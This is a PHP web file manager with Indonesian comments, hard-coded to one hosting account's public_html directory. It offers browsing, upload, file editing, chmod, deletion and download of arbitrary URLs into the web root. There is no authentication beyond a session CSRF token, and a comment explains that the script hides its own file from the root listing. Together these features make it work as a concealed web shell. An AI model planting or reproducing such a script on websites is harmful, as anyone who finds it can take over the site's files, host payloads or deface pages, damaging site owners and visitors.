<?php
// Folder awal yang dikelola.
$baseDir = realpath('/home/1361452.cloudwaysapps.com/hhtruumdvy/public_html/');

if ($baseDir === false || !is_dir($baseDir) || !is_readable($baseDir)) {
    http_response_code(403);
    exit('Folder awal tidak tersedia atau tidak dapat dibaca oleh server.');
}

if (session_status() !== PHP_SESSION_ACTIVE) {
    session_start();
}

if (empty($_SESSION['csrf_token'])) {
    $_SESSION['csrf_token'] = bin2hex(random_bytes(32));
}

$currentDir = $baseDir;
$message = '';
$editContent = null;
$editName = '';

function h(string $value): string
{
    return htmlspecialchars($value, ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8');
}

function safeName(string $name): ?string
{
    $name = basename(str_replace('\\', '/', $name));

    if (
        $name === '' ||
        $name === '.' ||
        $name === '..' ||
        preg_match('/[\x00-\x1F\x7F]/', $name)
    ) {
        return null;
    }

    return $name;
}

function isInsideBase(string $path, string $baseDir): bool
{
    return $path === $baseDir ||
        strpos($path, $baseDir . DIRECTORY_SEPARATOR) === 0;
}

function filePath(string $directory, string $name): ?string
{
    $name = safeName($name);

    if ($name === null) {
        return null;
    }

    $path = $directory . DIRECTORY_SEPARATOR . $name;

    // Jangan mengakses symlink.
    if (is_link($path)) {
        return null;
    }

    return $path;
}

function deleteDirectory(string $directory): bool
{
    if (is_link($directory) || !is_dir($directory)) {
        return false;
    }

    $items = @scandir($directory);

    if ($items === false) {
        return false;
    }

    foreach ($items as $item) {
        if ($item === '.' || $item === '..') {
            continue;
        }

        $path = $directory . DIRECTORY_SEPARATOR . $item;

        // Hapus symlink-nya saja, jangan mengikuti targetnya.
        if (is_link($path)) {
            if (!@unlink($path)) {
                return false;
            }
        } elseif (is_dir($path)) {
            if (!deleteDirectory($path)) {
                return false;
            }
        } elseif (!@unlink($path)) {
            return false;
        }
    }

    return @rmdir($directory);
}

// Buka folder berdasarkan path relatif terhadap folder awal.
$relativeDir = str_replace('\\', '/', (string)($_GET['dir'] ?? ''));

if ($relativeDir !== '') {
    $parts = explode('/', $relativeDir);
    $validParts = true;

    foreach ($parts as $part) {
        if (
            $part === '' ||
            $part === '.' ||
            $part === '..' ||
            preg_match('/[\x00-\x1F\x7F]/', $part)
        ) {
            $validParts = false;
            break;
        }
    }

    if (!$validParts) {
        $message = 'Path folder tidak valid.';
    } else {
        $candidate = realpath(
            $baseDir . DIRECTORY_SEPARATOR .
            implode(DIRECTORY_SEPARATOR, $parts)
        );

        if (
            $candidate !== false &&
            is_dir($candidate) &&
            is_readable($candidate) &&
            isInsideBase($candidate, $baseDir)
        ) {
            $currentDir = $candidate;
        } else {
            $message = 'Folder tidak ditemukan atau tidak dapat diakses.';
        }
    }
}

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $postedToken = (string)($_POST['csrf_token'] ?? '');

    if (
        $postedToken === '' ||
        !hash_equals($_SESSION['csrf_token'], $postedToken)
    ) {
        http_response_code(403);
        exit('Permintaan tidak valid. Muat ulang halaman dan coba lagi.');
    }

    $action = (string)($_POST['action'] ?? '');

    // Buat file kosong di folder yang sedang dibuka.
    if ($action === 'create_file') {
        $filename = safeName((string)($_POST['name'] ?? ''));
        $target = $filename !== null
            ? filePath($currentDir, $filename)
            : null;

        if ($target === null) {
            $message = 'Nama file tidak valid.';
        } elseif (!is_writable($currentDir)) {
            $message = 'Folder tidak dapat ditulisi oleh PHP.';
        } elseif (file_exists($target)) {
            $message = 'File atau folder dengan nama tersebut sudah ada.';
        } elseif (@file_put_contents($target, '', LOCK_EX) === false) {
            $message = 'Gagal membuat file.';
        } else {
            $message = 'File berhasil dibuat: ' . $filename;
        }
    }

    // Buat folder baru di folder yang sedang dibuka.
    elseif ($action === 'create_folder') {
        $folderName = safeName((string)($_POST['name'] ?? ''));
        $target = $folderName !== null
            ? filePath($currentDir, $folderName)
            : null;

        if ($target === null) {
            $message = 'Nama folder tidak valid.';
        } elseif (!is_writable($currentDir)) {
            $message = 'Folder tidak dapat ditulisi oleh PHP.';
        } elseif (file_exists($target)) {
            $message = 'File atau folder dengan nama tersebut sudah ada.';
        } elseif (!@mkdir($target, 0755)) {
            $message = 'Gagal membuat folder.';
        } else {
            $message = 'Folder berhasil dibuat: ' . $folderName;
        }
    }

    // Unduh URL ke folder yang sedang dibuka.
    elseif ($action === 'download') {
        $url = trim((string)($_POST['url'] ?? ''));

        if (!filter_var($url, FILTER_VALIDATE_URL)) {
            $message = 'URL tidak valid.';
        } elseif (!in_array(
            strtolower((string)(parse_url($url, PHP_URL_SCHEME) ?? '')),
            ['http', 'https'],
            true
        )) {
            $message = 'Hanya URL HTTP/HTTPS yang didukung.';
        } elseif (!function_exists('curl_init')) {
            $message = 'Ekstensi cURL PHP belum aktif.';
        } elseif (!is_writable($currentDir)) {
            $message = 'Folder tidak dapat ditulisi oleh PHP.';
        } else {
            $urlPath = rawurldecode(
                (string)(parse_url($url, PHP_URL_PATH) ?? '')
            );
            $filename = safeName(basename($urlPath)) ?? 'download';

            if ($filename === '') {
                $filename = 'download';
            }

            $destination = filePath($currentDir, $filename);
            $temporary = tempnam($currentDir, 'download_');

            if ($destination === null || $temporary === false) {
                $message = 'Tidak bisa membuat file sementara. Periksa izin folder.';
            } else {
                $fp = fopen($temporary, 'wb');

                if ($fp === false) {
                    @unlink($temporary);
                    $message = 'Tidak bisa membuka file sementara.';
                } else {
                    $ch = curl_init($url);

                    curl_setopt_array($ch, [
                        CURLOPT_FILE => $fp,
                        CURLOPT_FOLLOWLOCATION => true,
                        CURLOPT_MAXREDIRS => 5,
                        CURLOPT_CONNECTTIMEOUT => 10,
                        CURLOPT_TIMEOUT => 60,
                        CURLOPT_PROTOCOLS => CURLPROTO_HTTP | CURLPROTO_HTTPS,
                        CURLOPT_REDIR_PROTOCOLS => CURLPROTO_HTTP | CURLPROTO_HTTPS,
                        CURLOPT_FAILONERROR => true,
                        CURLOPT_USERAGENT => 'Mozilla/5.0',
                    ]);

                    $ok = curl_exec($ch);
                    $error = curl_error($ch);
                    $status = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE);

                    curl_close($ch);
                    fclose($fp);

                    clearstatcache(true, $temporary);
                    $size = @filesize($temporary);

                    if (
                        $ok === false ||
                        $status < 200 ||
                        $status >= 300 ||
                        !$size
                    ) {
                        @unlink($temporary);
                        $message = 'Unduhan gagal atau kosong. HTTP ' . $status .
                            ($error !== '' ? ' — ' . $error : '');
                    } elseif (!@rename($temporary, $destination)) {
                        @unlink($temporary);
                        $message = 'Gagal menyimpan file. Periksa izin folder.';
                    } else {
                        $message = 'Berhasil mengunduh: ' . $filename;
                    }
                }
            }
        }
    }

    // Upload file ke folder yang sedang dibuka.
    elseif ($action === 'upload') {
        if (!is_writable($currentDir)) {
            $message = 'Folder tidak dapat ditulisi oleh PHP.';
        } elseif (
            isset($_FILES['upload']) &&
            $_FILES['upload']['error'] === UPLOAD_ERR_OK
        ) {
            $filename = safeName((string)$_FILES['upload']['name']);
            $destination = $filename !== null
                ? filePath($currentDir, $filename)
                : null;

            if ($destination === null) {
                $message = 'Nama file tidak valid.';
            } elseif (!is_uploaded_file($_FILES['upload']['tmp_name'])) {
                $message = 'File upload tidak valid.';
            } elseif (file_exists($destination)) {
                $message = 'File atau folder dengan nama tersebut sudah ada.';
            } elseif (move_uploaded_file(
                $_FILES['upload']['tmp_name'],
                $destination
            )) {
                $message = 'Berhasil upload: ' . $filename;
            } else {
                $message = 'Upload gagal. Periksa izin folder dan batas upload server.';
            }
        } else {
            $uploadError = (int)($_FILES['upload']['error'] ?? UPLOAD_ERR_NO_FILE);

            $message = match ($uploadError) {
                UPLOAD_ERR_INI_SIZE, UPLOAD_ERR_FORM_SIZE =>
                    'Ukuran file melebihi batas upload server.',
                UPLOAD_ERR_PARTIAL =>
                    'File hanya ter-upload sebagian.',
                UPLOAD_ERR_NO_FILE =>
                    'Pilih file yang akan di-upload.',
                default =>
                    'Upload gagal. Periksa konfigurasi PHP/server.',
            };
        }
    }

    // Simpan perubahan isi file.
    elseif ($action === 'save') {
        $name = safeName((string)($_POST['name'] ?? ''));
        $target = $name !== null
            ? filePath($currentDir, $name)
            : null;

        if ($target === null || !is_file($target)) {
            $message = 'File tidak ditemukan atau nama tidak valid.';
        } elseif (!isset($_POST['content'])) {
            $message = 'Isi file tidak ditemukan.';
        } elseif (!is_writable($target)) {
            $message = 'File tidak dapat ditulisi oleh PHP.';
        } elseif (@file_put_contents(
            $target,
            (string)$_POST['content'],
            LOCK_EX
        ) === false) {
            $message = 'Gagal menyimpan file.';
        } else {
            $message = 'Perubahan berhasil disimpan: ' . $name;
        }
    }

    // Rename file.
    elseif ($action === 'rename') {
        $oldName = safeName((string)($_POST['old_name'] ?? ''));
        $newName = safeName((string)($_POST['new_name'] ?? ''));

        $oldPath = $oldName !== null
            ? filePath($currentDir, $oldName)
            : null;
        $newPath = $newName !== null
            ? filePath($currentDir, $newName)
            : null;

        if ($oldPath === null || $newPath === null || !is_file($oldPath)) {
            $message = 'File tidak ditemukan atau nama tidak valid.';
        } elseif (!is_writable($currentDir)) {
            $message = 'Folder tidak dapat diubah oleh PHP.';
        } elseif (file_exists($newPath)) {
            $message = 'Nama tujuan sudah digunakan.';
        } elseif (@rename($oldPath, $newPath)) {
            $message = 'Berhasil rename menjadi: ' . $newName;
        } else {
            $message = 'Rename gagal. Periksa izin folder.';
        }
    }

    // Ubah permission file.
    elseif ($action === 'chmod') {
        $name = safeName((string)($_POST['name'] ?? ''));
        $target = $name !== null
            ? filePath($currentDir, $name)
            : null;
        $modeInput = trim((string)($_POST['mode'] ?? ''));

        if ($target === null || !is_file($target)) {
            $message = 'File tidak ditemukan atau nama tidak valid.';
        } elseif (!preg_match('/^(?:0?[0-7]{3,4})$/', $modeInput)) {
            $message = 'Mode chmod tidak valid. Contoh: 644 atau 0644.';
        } else {
            $mode = intval($modeInput, 8);

            if (@chmod($target, $mode)) {
                $message = sprintf('chmod berhasil: %s → %04o', $name, $mode);
            } else {
                $message = 'chmod gagal. Periksa izin server.';
            }
        }
    }

    // Hapus file atau folder.
    elseif ($action === 'delete') {
        $name = safeName((string)($_POST['name'] ?? ''));
        $target = $name !== null
            ? filePath($currentDir, $name)
            : null;

        if (
            $target === null ||
            (!is_file($target) && !is_dir($target))
        ) {
            $message = 'File atau folder tidak ditemukan.';
        } elseif (!is_writable($currentDir)) {
            $message = 'Folder induk tidak dapat diubah oleh PHP.';
        } elseif (is_dir($target)) {
            if (deleteDirectory($target)) {
                $message = 'Folder dan seluruh isinya berhasil dihapus: ' . $name;
            } else {
                $message = 'Folder gagal dihapus. Periksa izin file dan folder di dalamnya.';
            }
        } elseif (@unlink($target)) {
            $message = 'File berhasil dihapus: ' . $name;
        } else {
            $message = 'File gagal dihapus. Periksa izin folder.';
        }
    }

    // Buka file untuk diedit.
    elseif ($action === 'edit') {
        $name = safeName((string)($_POST['name'] ?? ''));
        $target = $name !== null
            ? filePath($currentDir, $name)
            : null;

        if ($target !== null && is_file($target) && is_readable($target)) {
            $editName = $name;
            $editContent = file_get_contents($target);

            if ($editContent === false) {
                $editName = '';
                $editContent = null;
                $message = 'Gagal membaca file.';
            }
        } else {
            $message = 'File tidak ditemukan atau tidak bisa dibaca.';
        }
    }
}

// Daftar folder dan file pada lokasi saat ini.
$items = [];

foreach (scandir($currentDir) ?: [] as $item) {
    if ($item === '.' || $item === '..') {
        continue;
    }

    $path = $currentDir . DIRECTORY_SEPARATOR . $item;

    // Jangan ikuti symlink.
    if (is_link($path)) {
        continue;
    }

    // Jangan tampilkan skrip file manager di folder awal.
    if ($currentDir === $baseDir && $item === basename(__FILE__)) {
        continue;
    }

    if (is_file($path) || is_dir($path)) {
        $items[] = $item;
    }
}

sort($items, SORT_NATURAL | SORT_FLAG_CASE);

$currentRelative = ltrim(
    substr($currentDir, strlen($baseDir)),
    DIRECTORY_SEPARATOR
);

$breadcrumbParts = $currentRelative === ''
    ? []
    : explode(DIRECTORY_SEPARATOR, $currentRelative);

$breadcrumbRelative = '';
?>
<!doctype html>
<html lang="id">
<head>
    <meta charset="utf-8">
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <title>Unduh &amp; File Manager</title>
    <style>
        body {
            max-width: 1100px;
            margin: 2rem auto;
            padding: 0 1rem;
            font: 16px sans-serif;
        }

        input, textarea, button {
            font: inherit;
            padding: .45rem;
        }

        input[type="text"], input[type="url"] {
            max-width: 100%;
            width: 22rem;
        }

        textarea {
            box-sizing: border-box;
            width: 100%;
            min-height: 20rem;
        }

        table {
            border-collapse: collapse;
            width: 100%;
        }

        th, td {
            border: 1px solid #ccc;
            padding: .5rem;
            text-align: left;
            vertical-align: top;
        }

        .inline {
            display: inline-flex;
            gap: .3rem;
            align-items: center;
            margin: .15rem;
        }

        .message {
            padding: .7rem;
            background: #eef5ff;
        }

        .breadcrumb {
            overflow-wrap: anywhere;
        }

        .file-form {
            margin-bottom: 1.5rem;
        }
    </style>
</head>
<body>
    <h1>Unduh &amp; File Manager</h1>

    <?php if ($message !== ''): ?>
        <p class="message"><?= h($message) ?></p>
    <?php endif; ?>

    <p class="breadcrumb">
        <strong>Lokasi:</strong>
        <a href="?">Folder awal (/home/1361452.cloudwaysapps.com/hhtruumdvy/public_html/)</a>

        <?php foreach ($breadcrumbParts as $part): ?>
            <?php
            $breadcrumbRelative = $breadcrumbRelative === ''
                ? $part
                : $breadcrumbRelative . DIRECTORY_SEPARATOR . $part;

            $breadcrumbUrlPath = str_replace(
                DIRECTORY_SEPARATOR,
                '/',
                $breadcrumbRelative
            );
            ?>
            /
            <a href="?dir=<?= rawurlencode($breadcrumbUrlPath) ?>">
                <?= h($part) ?>
            </a>
        <?php endforeach; ?>
    </p>

    <h2>Buat file</h2>
    <form method="post" class="file-form">
        <input type="hidden" name="csrf_token" value="<?= h($_SESSION['csrf_token']) ?>">
        <input type="hidden" name="action" value="create_file">
        <input type="text" name="name" placeholder="contoh.txt" required>
        <button type="submit">Buat file</button>
    </form>

    <h2>Buat folder</h2>
    <form method="post" class="file-form">
        <input type="hidden" name="csrf_token" value="<?= h($_SESSION['csrf_token']) ?>">
        <input type="hidden" name="action" value="create_folder">
        <input type="text" name="name" placeholder="nama-folder" required>
        <button type="submit">Buat folder</button>
    </form>

    <h2>Unduh dari URL</h2>
    <form method="post">
        <input type="hidden" name="csrf_token" value="<?= h($_SESSION['csrf_token']) ?>">
        <input type="hidden" name="action" value="download">
        <input type="url" name="url" placeholder="https://example.com/file.zip" required>
        <button type="submit">Unduh</button>
    </form>

    <h2>Upload file</h2>
    <form method="post" enctype="multipart/form-data">
        <input type="hidden" name="csrf_token" value="<?= h($_SESSION['csrf_token']) ?>">
        <input type="hidden" name="action" value="upload">
        <input type="file" name="upload" required>
        <button type="submit">Upload</button>
    </form>

    <h2>Isi folder</h2>

    <?php if ($currentRelative !== ''): ?>
        <?php
        $parentRelative = dirname($currentRelative);

        if ($parentRelative === '.') {
            $parentUrl = '?';
        } else {
            $parentUrl = '?dir=' . rawurlencode(
                str_replace(DIRECTORY_SEPARATOR, '/', $parentRelative)
            );
        }
        ?>
        <p><a href="<?= h($parentUrl) ?>">↑ Naik satu folder</a></p>
    <?php endif; ?>

    <?php if (!$items): ?>
        <p>Folder ini kosong.</p>
    <?php else: ?>
        <table>
            <thead>
                <tr>
                    <th>Nama</th>
                    <th>Jenis / Ukuran</th>
                    <th>Aksi</th>
                </tr>
            </thead>
            <tbody>
            <?php foreach ($items as $item): ?>
                <?php
                $fullPath = $currentDir . DIRECTORY_SEPARATOR . $item;
                $isDirectory = is_dir($fullPath);
                ?>
                <tr>
                    <td>
                        <?php if ($isDirectory): ?>
                            <?php
                            $childRelative = $currentRelative === ''
                                ? $item
                                : $currentRelative . DIRECTORY_SEPARATOR . $item;

                            $childRelative = str_replace(
                                DIRECTORY_SEPARATOR,
                                '/',
                                $childRelative
                            );
                            ?>
                            <a href="?dir=<?= rawurlencode($childRelative) ?>">
                                📁 <?= h($item) ?>
                            </a>
                        <?php else: ?>
                            <?= h($item) ?>
                        <?php endif; ?>
                    </td>

                    <td>
                        <?php if ($isDirectory): ?>
                            Folder
                        <?php else: ?>
                            <?= number_format((int)@filesize($fullPath)) ?> byte
                        <?php endif; ?>
                    </td>

                    <td>
                        <?php if (!$isDirectory): ?>
                            <?php
                            $permissions = @fileperms($fullPath);
                            $currentMode = $permissions === false
                                ? '0644'
                                : sprintf('%04o', $permissions & 0777);
                            ?>

                            <form method="post" class="inline">
                                <input type="hidden" name="csrf_token" value="<?= h($_SESSION['csrf_token']) ?>">
                                <input type="hidden" name="action" value="edit">
                                <input type="hidden" name="name" value="<?= h($item) ?>">
                                <button type="submit">Edit</button>
                            </form>

                            <form method="post" class="inline">
                                <input type="hidden" name="csrf_token" value="<?= h($_SESSION['csrf_token']) ?>">
                                <input type="hidden" name="action" value="rename">
                                <input type="hidden" name="old_name" value="<?= h($item) ?>">
                                <input type="text" name="new_name" value="<?= h($item) ?>" required>
                                <button type="submit">Rename</button>
                            </form>

                            <form method="post" class="inline">
                                <input type="hidden" name="csrf_token" value="<?= h($_SESSION['csrf_token']) ?>">
                                <input type="hidden" name="action" value="chmod">
                                <input type="hidden" name="name" value="<?= h($item) ?>">
                                <input
                                    type="text"
                                    name="mode"
                                    value="<?= h($currentMode) ?>"
                                    pattern="0?[0-7]{3,4}"
                                    size="5"
                                    required
                                >
                                <button type="submit">Chmod</button>
                            </form>

                            <form
                                method="post"
                                class="inline"
                                onsubmit="return confirm('Hapus file <?= h($item) ?>? Tindakan ini tidak dapat dibatalkan.');"
                            >
                                <input type="hidden" name="csrf_token" value="<?= h($_SESSION['csrf_token']) ?>">
                                <input type="hidden" name="action" value="delete">
                                <input type="hidden" name="name" value="<?= h($item) ?>">
                                <button type="submit">Hapus</button>
                            </form>
                        <?php else: ?>
                            <form
                                method="post"
                                class="inline"
                                onsubmit="return confirm('Hapus folder <?= h($item) ?> beserta seluruh isinya? Tindakan ini tidak dapat dibatalkan.');"
                            >
                                <input type="hidden" name="csrf_token" value="<?= h($_SESSION['csrf_token']) ?>">
                                <input type="hidden" name="action" value="delete">
                                <input type="hidden" name="name" value="<?= h($item) ?>">
                                <button type="submit">Hapus folder</button>
                            </form>
                        <?php endif; ?>
                    </td>
                </tr>
            <?php endforeach; ?>
            </tbody>
        </table>
    <?php endif; ?>

    <?php if ($editContent !== null): ?>
        <h2>Edit: <?= h($editName) ?></h2>

        <form method="post">
            <input type="hidden" name="csrf_token" value="<?= h($_SESSION['csrf_token']) ?>">
            <input type="hidden" name="action" value="save">
            <input type="hidden" name="name" value="<?= h($editName) ?>">
            <textarea name="content" spellcheck="false"><?= h($editContent) ?></textarea>
            <button type="submit">Simpan perubahan</button>
        </form>
    <?php endif; ?>
</body>
</html>
